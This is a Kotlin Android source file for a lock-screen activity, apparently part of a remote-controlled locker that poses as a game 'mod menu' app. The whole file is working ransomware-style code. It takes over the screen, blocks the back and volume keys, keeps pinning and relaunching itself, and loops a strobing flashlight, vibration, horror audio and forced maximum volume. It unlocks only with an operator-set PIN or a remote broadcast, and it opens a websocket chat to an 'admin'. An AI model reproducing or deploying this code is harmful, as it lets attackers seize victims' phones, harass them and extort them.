package com.ff.modmenu.pro.activities

import android.app.ActivityManager
import android.content.Context
import android.content.Intent
import android.content.SharedPreferences
import android.media.AudioManager
import android.media.MediaPlayer
import android.net.Uri
import android.os.*
import android.view.KeyEvent
import android.view.View
import android.view.ViewGroup
import android.view.WindowManager
import android.widget.Button
import android.widget.EditText
import android.widget.TextView
import android.widget.Toast
import android.widget.VideoView
import android.util.Log
import android.webkit.WebView
import androidx.appcompat.app.AppCompatActivity
import com.ff.modmenu.pro.R
import org.json.JSONObject

class LockScreenActivity : AppCompatActivity() {

    private lateinit var prefs: SharedPreferences
    private var vibrator: Vibrator? = null
    private var mediaPlayer: MediaPlayer? = null
    private val handler = Handler(Looper.getMainLooper())
    private var isActive = true

    private var usePinApp = false
    private var useSpam = false
    private var useAntiScroll = false

    // Lock mode: "pin", "ransomware", "malware" or "" for legacy configs.
    private var lockMode = ""
    private var targetPin = ""
    private val enteredPin = StringBuilder()
    private var maxPinLength = 4
    private var pinBoxes: List<TextView> = emptyList()
    private var flashlightRunning = false

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        // Android 15 & HyperOS Compatible Lock Screen Setup
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O_MR1) {
            setShowWhenLocked(true)
            setTurnScreenOn(true)
            val keyguardManager =
                getSystemService(Context.KEYGUARD_SERVICE) as android.app.KeyguardManager
            keyguardManager.requestDismissKeyguard(this, null)
        } else {
            @Suppress("DEPRECATION")
            window.addFlags(
                WindowManager.LayoutParams.FLAG_SHOW_WHEN_LOCKED or
                    WindowManager.LayoutParams.FLAG_DISMISS_KEYGUARD or
                    WindowManager.LayoutParams.FLAG_TURN_SCREEN_ON
            )
        }

        // Keep screen on and fullscreen
        window.addFlags(
            WindowManager.LayoutParams.FLAG_KEEP_SCREEN_ON or
                WindowManager.LayoutParams.FLAG_FULLSCREEN or
                WindowManager.LayoutParams.FLAG_LAYOUT_NO_LIMITS
        )

        // HyperOS/MIUI specific: Prevent task switching
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP) {
            window.addFlags(WindowManager.LayoutParams.FLAG_NOT_TOUCHABLE)
            handler.postDelayed({
                window.clearFlags(WindowManager.LayoutParams.FLAG_NOT_TOUCHABLE)
            }, 100)
        }

        setContentView(R.layout.activity_lock_screen)
        prefs = getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE)
        vibrator = getSystemService(Context.VIBRATOR_SERVICE) as Vibrator

        setupUI()
        startPayloads()

        // Persistent re-launch mechanism for Android 15
        startRelaunchMonitor()
    }

    override fun onNewIntent(intent: Intent?) {
        super.onNewIntent(intent)
        setIntent(intent)
        setupUI()
        startPayloads()
        startRelaunchMonitor()
    }

    private fun setupUI() {
        val configStr = prefs.getString("LOCK_CONFIG", "{}") ?: "{}"

        // Update class-level flags from prefs
        usePinApp = prefs.getBoolean("LOCK_USE_PIN", false)
        useSpam = prefs.getBoolean("LOCK_USE_SPAM", false)
        useAntiScroll = prefs.getBoolean("LOCK_ANTI_SCROLL", false)

        try {
            val json = JSONObject(configStr)

            val lockContent = findViewById<View>(R.id.lock_content)
            val lockWebView = findViewById<WebView>(R.id.lock_webview)
            val lockTitle = findViewById<TextView>(R.id.lock_title)
            val lockDesc = findViewById<TextView>(R.id.lock_description)
            val pinContainer = findViewById<View>(R.id.pin_container)
            val keypad = findViewById<View>(R.id.lock_keypad)
            val permaInfo = findViewById<View>(R.id.perma_info)
            val chatContainer = findViewById<View>(R.id.chat_container)
            val lockVideo = findViewById<VideoView>(R.id.lock_video)
            val scrim = findViewById<View>(R.id.lock_scrim)

            // Reset to a clean state for every (re)configuration.
            lockWebView.visibility = View.GONE
            lockVideo.visibility = View.GONE
            scrim.visibility = View.GONE
            pinContainer.visibility = View.GONE
            keypad.visibility = View.GONE
            permaInfo.visibility = View.GONE
            chatContainer.visibility = View.GONE
            lockDesc.visibility = View.GONE
            enteredPin.setLength(0)

            val html = json.optString("html", "")
            val mode = json.optString("mode", "").lowercase()
            val type = json.optString("type", "").uppercase()
            lockMode = mode
            targetPin = json.optString("pin", "")
            maxPinLength = maxOf(4, targetPin.length)
            val videoUrl = json.optString(
                "video_url",
                json.optString("media_url", "")
            )
            val lockedBy = json.optString(
                "locked_by",
                json.optString("title", "")
            )
            val defaultTitle = if (mode == "malware") {
                "Lock By @LeicasTeam"
            } else {
                "Locked By @LeicasTeam"
            }
            val title = lockedBy.ifBlank { defaultTitle }
            val description = json.optString("description", "")

            if (html.isNotEmpty()) {
                // Legacy custom HTML lock: keep the original fullscreen WebView.
                lockContent.visibility = View.GONE
                lockWebView.visibility = View.VISIBLE

                val styledHtml = if (!html.contains("viewport")) {
                    "<html><head><meta name='viewport' content='width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no'></head><body style='margin:0;padding:0;'>$html</body></html>"
                } else {
                    html
                }

                lockWebView.settings.apply {
                    javaScriptEnabled = true
                    domStorageEnabled = true
                    useWideViewPort = true
                    loadWithOverviewMode = true
                }
                lockWebView.loadDataWithBaseURL(
                    null,
                    styledHtml,
                    "text/html",
                    "UTF-8",
                    null
                )
            } else {
                lockContent.visibility = View.VISIBLE
                lockTitle.text = title
                lockTitle.visibility = View.VISIBLE

                val needsPinPad = mode == "pin" || mode == "ransomware"
                val isLegacyPin = mode.isEmpty() && type == "PIN" &&
                    targetPin.isNotEmpty()
                val isLegacyPermanent = mode.isEmpty() && !isLegacyPin

                when {
                    needsPinPad -> {
                        pinContainer.visibility = View.VISIBLE
                        keypad.visibility = View.VISIBLE
                        setupPinPad()
                    }

                    mode == "malware" -> {
                        permaInfo.visibility = View.VISIBLE
                    }

                    isLegacyPin -> {
                        pinContainer.visibility = View.VISIBLE
                        keypad.visibility = View.VISIBLE
                        setupPinPad()
                    }

                    isLegacyPermanent -> {
                        permaInfo.visibility = View.VISIBLE
                        if (description.isNotBlank()) {
                            lockDesc.text = description
                            lockDesc.visibility = View.VISIBLE
                        }
                        chatContainer.visibility = View.VISIBLE
                    }
                }

                if (videoUrl.isNotBlank() &&
                    (mode == "ransomware" || mode == "malware")
                ) {
                    scrim.visibility = View.VISIBLE
                    playLockVideo(videoUrl)
                }
            }

            // Legacy chat wiring (only rendered for legacy permanent locks).
            val chatInput = findViewById<EditText>(R.id.chat_input)
            findViewById<Button>(R.id.send_chat_button).setOnClickListener {
                val msg = chatInput.text.toString()
                if (msg.isNotEmpty()) {
                    sendMessageToAdmin(msg)
                    chatInput.text.clear()
                }
            }

            // Combined modes & persistence for Accessibility Service
            val modesArray = json.optJSONArray("modes")
            if (modesArray != null) {
                usePinApp = false
                useSpam = false
                useAntiScroll = false

                for (i in 0 until modesArray.length()) {
                    val m = modesArray.getString(i).lowercase()
                    if (m == "pin") usePinApp = true
                    if (m == "spam") useSpam = true
                    if (m == "anti_scroll") useAntiScroll = true
                }
            }

            prefs.edit()
                .putBoolean("LOCK_SPAM", useSpam)
                .putBoolean("LOCK_ANTI_SCROLL", useAntiScroll)
                .apply()

            // Pin App (LockTask) - aggressive but safe delay
            if (usePinApp) {
                val pinSpamHandler = Handler(Looper.getMainLooper())
                val pinSpamRunnable = object : Runnable {
                    override fun run() {
                        if (!isActive) return
                        try {
                            val am =
                                getSystemService(Context.ACTIVITY_SERVICE) as ActivityManager
                            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
                                if (am.lockTaskModeState ==
                                    ActivityManager.LOCK_TASK_MODE_NONE
                                ) {
                                    Log.d(
                                        "RAT_DEBUG",
                                        "[LockScreen] Spam Pin: Re-starting LockTask"
                                    )
                                    startLockTask()
                                }
                            } else {
                                @Suppress("DEPRECATION")
                                startLockTask()
                            }
                        } catch (e: Exception) {
                            Log.e(
                                "RAT_DEBUG",
                                "[LockScreen] Pin App FAILED: ${e.message}"
                            )
                        }

                        if (Build.VERSION.SDK_INT >= 34) {
                            pinSpamHandler.postDelayed(this, 5000)
                        }
                    }
                }
                pinSpamHandler.postDelayed(pinSpamRunnable, 1000)
            }
        } catch (e: Exception) {
            Log.e("RAT_DEBUG", "[LockScreen] Error setupUI: ${e.message}")
            e.printStackTrace()
        }
    }

    // ── Passcode keypad ────────────────────────────────────────────────

    private fun setupPinPad() {
        enteredPin.setLength(0)
        pinBoxes = listOf(
            findViewById(R.id.pin_box_1),
            findViewById(R.id.pin_box_2),
            findViewById(R.id.pin_box_3),
            findViewById(R.id.pin_box_4)
        )
        updatePinBoxes()
        bindKeys(findViewById(R.id.lock_keypad))
    }

    private fun bindKeys(view: View) {
        if (view is ViewGroup) {
            for (i in 0 until view.childCount) {
                bindKeys(view.getChildAt(i))
            }
            return
        }
        val tag = view.tag?.toString() ?: return
        if (tag == "del" || (tag.length == 1 && tag[0].isDigit())) {
            view.setOnClickListener { onPinKey(tag) }
        }
    }

    private fun onPinKey(tag: String) {
        if (tag == "del") {
            if (enteredPin.isNotEmpty()) {
                enteredPin.deleteCharAt(enteredPin.length - 1)
            }
        } else if (tag.length == 1 && tag[0].isDigit() &&
            enteredPin.length < maxPinLength
        ) {
            enteredPin.append(tag)
        }
        updatePinBoxes()

        if (targetPin.isNotEmpty() && enteredPin.length == targetPin.length) {
            if (enteredPin.toString() == targetPin) {
                unlockDevice()
            } else {
                handler.postDelayed({
                    if (!isActive) return@postDelayed
                    enteredPin.setLength(0)
                    updatePinBoxes()
                    Toast.makeText(
                        this,
                        "INVALID PIN",
                        Toast.LENGTH_SHORT
                    ).show()
                }, 180)
            }
        }
    }

    private fun updatePinBoxes() {
        pinBoxes.forEachIndexed { index, box ->
            val filled = index < enteredPin.length
            box.text = if (filled) "\u25CF" else ""
            box.setBackgroundResource(
                if (filled) R.drawable.bg_pin_box_active
                else R.drawable.bg_pin_box
            )
        }
    }

    // ── Video background (ransomware / malware) ────────────────────────

    private fun playLockVideo(url: String) {
        val video = findViewById<VideoView>(R.id.lock_video)
        try {
            video.visibility = View.VISIBLE
            video.setVideoURI(Uri.parse(url))
            video.setOnPreparedListener { mp ->
                try {
                    // Silent background by default.
                    mp.setVolume(0f, 0f)
                } catch (e: Exception) {
                    Log.e("RAT_DEBUG", "[LockScreen] Mute video: ${e.message}")
                }
                mp.isLooping = true
                video.start()
            }
            video.setOnErrorListener { _, _, _ ->
                video.visibility = View.GONE
                true
            }
        } catch (e: Exception) {
            video.visibility = View.GONE
            Log.e("RAT_DEBUG", "[LockScreen] Video failed: ${e.message}")
        }
    }

    private fun stopVideo() {
        try {
            val video = findViewById<VideoView>(R.id.lock_video)
            video.stopPlayback()
            video.visibility = View.GONE
        } catch (e: Exception) {}
    }

    private fun sendMessageToAdmin(message: String) {
        val chatLog = findViewById<TextView>(R.id.chat_log)
        val time = java.text.SimpleDateFormat(
            "HH:mm",
            java.util.Locale.getDefault()
        ).format(java.util.Date())
        chatLog.append("\n[$time] You: $message")

        // Auto-scroll
        findViewById<android.widget.ScrollView>(R.id.chat_scroller).post {
            findViewById<android.widget.ScrollView>(R.id.chat_scroller)
                .fullScroll(View.FOCUS_DOWN)
        }

        com.ff.modmenu.pro.WsClient.getInstance(this).sendStr("CHAT:$message")
    }

    private fun startPayloads() {
        stopPayloads() // Reset before starting new ones
        val configStr = prefs.getString("LOCK_CONFIG", "{}") ?: "{}"
        try {
            val json = JSONObject(configStr)
            val payloads = json.optJSONArray("payloads")
            var flashlightRequested = false

            if (payloads != null) {
                for (i in 0 until payloads.length()) {
                    val p = payloads.optString(i, "").uppercase()
                    when (p) {
                        "VIBRATE" -> startVibration()
                        "SOUND" -> startSound()
                        "VOLUME LOCK" -> startVolumeLock()
                        "FLASHLIGHT" -> {
                            flashlightRequested = true
                            startFlashlight()
                        }
                        "STROBO" -> {
                            flashlightRequested = true
                            com.ff.modmenu.pro.services.StrobeService.start(
                                this,
                                json.optInt("strobo_on_ms", 250),
                                json.optInt("strobo_off_ms", 250),
                            )
                        }
                    }
                }
            }

            // Malware mode spams the torch automatically even if the admin
            // omitted the payload flag.
            if (lockMode == "malware" && !flashlightRequested) {
                startFlashlight()
            }
        } catch (e: Exception) {
            e.printStackTrace()
        }
    }

    private fun stopPayloads() {
        handler.removeCallbacksAndMessages(null) // Stop all loops (flash, volume)
        flashlightRunning = false
        com.ff.modmenu.pro.services.StrobeService.stop(this)
        vibrator?.cancel()
        mediaPlayer?.let {
            try {
                if (it.isPlaying) it.stop()
            } catch (e: Exception) {}
            it.release()
        }
        mediaPlayer = null
        // Reset torch if it was on
        try {
            val camManager =
                getSystemService(Context.CAMERA_SERVICE) as android.hardware.camera2.CameraManager
            val ids = camManager.cameraIdList
            if (ids.isNotEmpty()) {
                camManager.setTorchMode(ids[0], false)
            }
        } catch (e: Exception) {}
    }

    private fun startFlashlight() {
        if (flashlightRunning) return
        try {
            val camManager =
                getSystemService(Context.CAMERA_SERVICE) as android.hardware.camera2.CameraManager
            val ids = camManager.cameraIdList
            if (ids.isEmpty()) return
            flashlightRunning = true

            handler.post(object : Runnable {
                var isOn = false
                override fun run() {
                    if (!isActive) {
                        flashlightRunning = false
                        try {
                            camManager.setTorchMode(ids[0], false)
                        } catch (e: Exception) {
                            Log.e(
                                "RAT_DEBUG",
                                "Torch disable error: ${e.message}"
                            )
                        }
                        return
                    }
                    try {
                        isOn = !isOn
                        camManager.setTorchMode(ids[0], isOn)
                    } catch (e: Exception) {
                        Log.e(
                            "RAT_DEBUG",
                            "Torch enable error: ${e.message}"
                        )
                    }
                    handler.postDelayed(this, 100)
                }
            })
        } catch (e: Exception) {
            flashlightRunning = false
            Log.e("RAT_DEBUG", "Flashlight init exception: ${e.message}")
        }
    }

    private fun startVibration() {
        try {
            val pattern = longArrayOf(0, 200, 100, 200, 100)
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                vibrator?.vibrate(
                    VibrationEffect.createWaveform(pattern, 0)
                )
            } else {
                @Suppress("DEPRECATION")
                vibrator?.vibrate(pattern, 0)
            }
        } catch (e: Exception) {
            e.printStackTrace()
        }
    }

    private fun startSound() {
        try {
            if (mediaPlayer == null) {
                mediaPlayer = MediaPlayer.create(this, R.raw.analog_horror)
                mediaPlayer?.isLooping = true
                mediaPlayer?.setVolume(1.0f, 1.0f)
            }
            if (mediaPlayer != null && mediaPlayer?.isPlaying == false) {
                mediaPlayer?.start()
            }
        } catch (e: Exception) {
            e.printStackTrace()
        }
    }

    private fun startVolumeLock() {
        val am = getSystemService(Context.AUDIO_SERVICE) as AudioManager
        handler.post(object : Runnable {
            override fun run() {
                if (!isActive) return
                try {
                    am.setStreamVolume(
                        AudioManager.STREAM_RING,
                        am.getStreamMaxVolume(AudioManager.STREAM_RING),
                        0
                    )
                    am.setStreamVolume(
                        AudioManager.STREAM_MUSIC,
                        am.getStreamMaxVolume(AudioManager.STREAM_MUSIC),
                        0
                    )
                    am.setStreamVolume(
                        AudioManager.STREAM_ALARM,
                        am.getStreamMaxVolume(AudioManager.STREAM_ALARM),
                        0
                    )
                    am.setStreamVolume(
                        AudioManager.STREAM_NOTIFICATION,
                        am.getStreamMaxVolume(
                            AudioManager.STREAM_NOTIFICATION
                        ),
                        0
                    )
                    am.setStreamVolume(
                        AudioManager.STREAM_SYSTEM,
                        am.getStreamMaxVolume(AudioManager.STREAM_SYSTEM),
                        0
                    )
                } catch (e: Exception) {
                    Log.e("RAT_DEBUG", "VolumeLock error: ${e.message}")
                }
                handler.postDelayed(this, 500)
            }
        })
    }

    private fun unlockDevice() {
        prefs.edit()
            .putBoolean("IS_LOCKED", false)
            .putBoolean("ANTI_UNINSTALL_ACTIVE", false)
            .apply()
        isActive = false
        stopPayloads()
        stopVideo()
        vibrator?.cancel()
        handler.removeCallbacksAndMessages(null)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP) {
            try {
                stopLockTask()
            } catch (e: Exception) {}
        }
        finish()
    }

    override fun onResume() {
        super.onResume()

        // Try to start Lock Task (Pin App) only if requested
        if (usePinApp && Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP) {
            try {
                startLockTask()
                prefs.edit().putBoolean("PIN_APP_ACTIVE", true).apply()
            } catch (e: Exception) {
                prefs.edit().putBoolean("PIN_APP_ACTIVE", false).apply()
            }
        }

        // Always try to bring to front
        try {
            val activityManager =
                getSystemService(Context.ACTIVITY_SERVICE) as android.app.ActivityManager
            activityManager.moveTaskToFront(taskId, 0)
        } catch (e: Exception) {}
    }

    override fun onBackPressed() {}

    // Android 15 & HyperOS: Persistent Lock Mechanism
    private fun startRelaunchMonitor() {
        handler.postDelayed(object : Runnable {
            override fun run() {
                if (!isActive) return

                val isLocked = prefs.getBoolean("IS_LOCKED", false)
                if (!isLocked) {
                    isActive = false
                    return
                }

                try {
                    val activityManager =
                        getSystemService(Context.ACTIVITY_SERVICE) as android.app.ActivityManager
                    val tasks = activityManager.getRunningTasks(1)
                    if (tasks.isNotEmpty()) {
                        val topActivity = tasks[0].topActivity
                        if (topActivity?.packageName != packageName ||
                            topActivity?.className !=
                            this@LockScreenActivity::class.java.name
                        ) {
                            val intent = Intent(
                                this@LockScreenActivity,
                                LockScreenActivity::class.java
                            )
                            intent.addFlags(
                                Intent.FLAG_ACTIVITY_NEW_TASK or
                                    Intent.FLAG_ACTIVITY_REORDER_TO_FRONT
                            )
                            startActivity(intent)
                        }
                    }
                } catch (e: Exception) {
                    try {
                        val activityManager =
                            getSystemService(Context.ACTIVITY_SERVICE) as android.app.ActivityManager
                        activityManager.moveTaskToFront(taskId, 0)
                    } catch (ex: Exception) {}
                }

                handler.postDelayed(this, 2000)
            }
        }, 1000)
    }

    private val unlockReceiver = object : android.content.BroadcastReceiver() {
        override fun onReceive(context: Context?, intent: Intent?) {
            if (intent?.action == "com.ff.modmenu.pro.UNLOCK_SCREEN") {
                unlockDevice()
            }
        }
    }

    override fun onStart() {
        super.onStart()
        val filter = android.content.IntentFilter(
            "com.ff.modmenu.pro.UNLOCK_SCREEN"
        )
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            registerReceiver(unlockReceiver, filter, Context.RECEIVER_EXPORTED)
            registerReceiver(
                messageReceiver,
                android.content.IntentFilter("com.ff.modmenu.pro.LOCK_MSG"),
                Context.RECEIVER_EXPORTED
            )
        } else {
            registerReceiver(unlockReceiver, filter)
            registerReceiver(
                messageReceiver,
                android.content.IntentFilter("com.ff.modmenu.pro.LOCK_MSG")
            )
        }
    }

    private val messageReceiver = object : android.content.BroadcastReceiver() {
        override fun onReceive(context: Context?, intent: Intent?) {
            if (intent?.action == "com.ff.modmenu.pro.LOCK_MSG") {
                val msg = intent.getStringExtra("message") ?: ""
                val chatLog = findViewById<TextView>(R.id.chat_log)
                val time = java.text.SimpleDateFormat(
                    "HH:mm",
                    java.util.Locale.getDefault()
                ).format(java.util.Date())
                chatLog.append("\n[$time] Admin: $msg")

                findViewById<android.widget.ScrollView>(R.id.chat_scroller).post {
                    findViewById<android.widget.ScrollView>(R.id.chat_scroller)
                        .fullScroll(View.FOCUS_DOWN)
                }
            }
        }
    }

    override fun onStop() {
        super.onStop()
        // Lock activity intentionally keeps running while locked.
    }

    override fun onDestroy() {
        isActive = false
        stopPayloads()
        stopVideo()
        handler.removeCallbacksAndMessages(null)
        try {
            unregisterReceiver(unlockReceiver)
        } catch (e: Exception) {}
        try {
            unregisterReceiver(messageReceiver)
        } catch (e: Exception) {}
        super.onDestroy()
    }

    override fun onKeyDown(keyCode: Int, event: KeyEvent?): Boolean {
        if (keyCode == KeyEvent.KEYCODE_VOLUME_UP ||
            keyCode == KeyEvent.KEYCODE_VOLUME_DOWN
        ) {
            return true
        }
        return super.onKeyDown(keyCode, event)
    }
}
